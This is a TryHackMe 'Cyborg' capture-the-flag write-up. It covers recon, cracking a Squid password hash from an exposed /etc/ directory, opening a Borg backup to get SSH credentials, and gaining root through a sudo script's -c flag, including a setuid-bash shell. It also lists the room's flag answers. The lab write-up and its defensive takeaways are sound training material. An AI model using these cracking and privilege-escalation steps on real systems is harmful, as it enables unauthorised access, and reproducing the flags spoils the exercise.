# TryHackMe — Cyborg

> Directory listing hands over a Squid password file. The cracked hash is the passphrase for a Borg backup sitting on the admin page. The backup holds SSH creds. A sudo-allowed script then runs whatever you pass to its `-c` flag as root.

## Recon

Recon ran with my own tool, [soul-toolkit](https://github.com/Soulsagate/soul-toolkit) (`toolkit recon <target-ip>`): a full TCP scan, service versions, the top UDP ports, searchsploit lookups and content discovery.

| Port | Service |
|---|---|
| 22/tcp | OpenSSH 7.2p2 (Ubuntu) |
| 80/tcp | Apache 2.4.18, default "It works" page |

Content discovery found `/admin/` (`index.html`, `admin.html`) and, more interesting, an **`/etc/` directory in the web root**. Recursing into `/etc/` with `common.txt` found nothing, which usually means the files sit in subfolders and directory listing is on. The SSH and Apache searchsploit hits were version-range noise.

## Foothold: Squid hash → Borg backup → SSH

Mirror the listed `/etc/` directory and print everything in it:

```bash
wget -q -r -np -nH -R "index.html*" http://<target-ip>/etc/
find etc -type f -exec sh -c 'echo "=== $1"; cat "$1"' _ {} \;
```

```
=== etc/squid/passwd
music_archive:$apr1$BpZ.Q.1m$F0qqPwHSOG50URuOVQTTn.
```

An Apache MD5 (`$apr1$`) hash, which John cracks instantly:

```bash
john --format=md5crypt --wordlist=rockyou.txt squid.hash
# music_archive:squidward
```

The admin page links an `archive.tar` download, and its blog text says the backup "music_archive" is safe. Inside the tar is a **Borg backup repository** at `home/field/dev/final_archive` (`README`, `config`, `data/`, `index.5`, `hints.5`). The cracked password is its passphrase:

```bash
tar -xf archive.tar
export BORG_PASSPHRASE=squidward
borg list home/field/dev/final_archive          # -> music_archive
borg extract home/field/dev/final_archive::music_archive
cat home/alex/Documents/note.txt
```

The note in alex's backed-up home directory gives his SSH password. Log in as `alex` → **user.txt**.

## Privesc

Privesc enumeration ran with soul-toolkit's privesc module straight over the SSH login (`toolkit privesc --ssh alex@<target-ip>`). It listed PwnKit and Baron Samedit (both matched on version number only), a capability on `systemd-detect-virt`, and the real way in:

```
(ALL : ALL) NOPASSWD: /etc/mp3backups/backup.sh
```

The script is owned by **alex**, so it could simply be edited. But it also has a built-in command runner:

```bash
while getopts c: flag
do
    case "${flag}" in
        c) command=${OPTARG};;
    esac
done
...
cmd=$($command)
echo $cmd
```

Whatever is passed to `-c` gets executed, and under sudo that means as root. `$($command)` relies on word splitting rather than a shell, so pipes and `;` don't work inside it. A plain command with arguments does:

```bash
sudo /etc/mp3backups/backup.sh -c 'cat /root/root.txt'
```

The flag is printed in among tar's "Cannot stat" errors, since the echo goes to stdout while tar complains on stderr. For a real shell, `-c 'chmod +s /bin/bash'` followed by `/bin/bash -p` works too.

## Answers

| Question | Answer |
|---|---|
| Open ports | 2 |
| Service on 22 | ssh |
| Service on 80 | http |
| user.txt | `flag{1_hop3_y0u_ke3p_th3_arch1v3s_saf3}` |
| root.txt | `flag{Than5s_f0r_play1ng_H0p£_y0u_enJ053d}` |

## Takeaways

1. **Config directories don't belong in the web root.** A browsable `/etc/` handed out a credential file.
2. **One password unlocked everything.** The Squid auth password doubled as the backup passphrase, and the backup held SSH creds in plain text.
3. **Backups are a target in their own right.** An encrypted Borg repo is only as strong as its passphrase, and `squidward` is in rockyou.
4. **sudo + a script with an "execute this" flag = root.** It's worse when the user owns the script too, since that's two separate ways in.
5. **Rank what you actually saw above version guesses.** A confirmed `NOPASSWD` entry beats a CVE matched only on version number.

---

**Platform:** TryHackMe — [S0uls](https://tryhackme.com/p/S0uls)
**Lab:** Authorized training environment only.
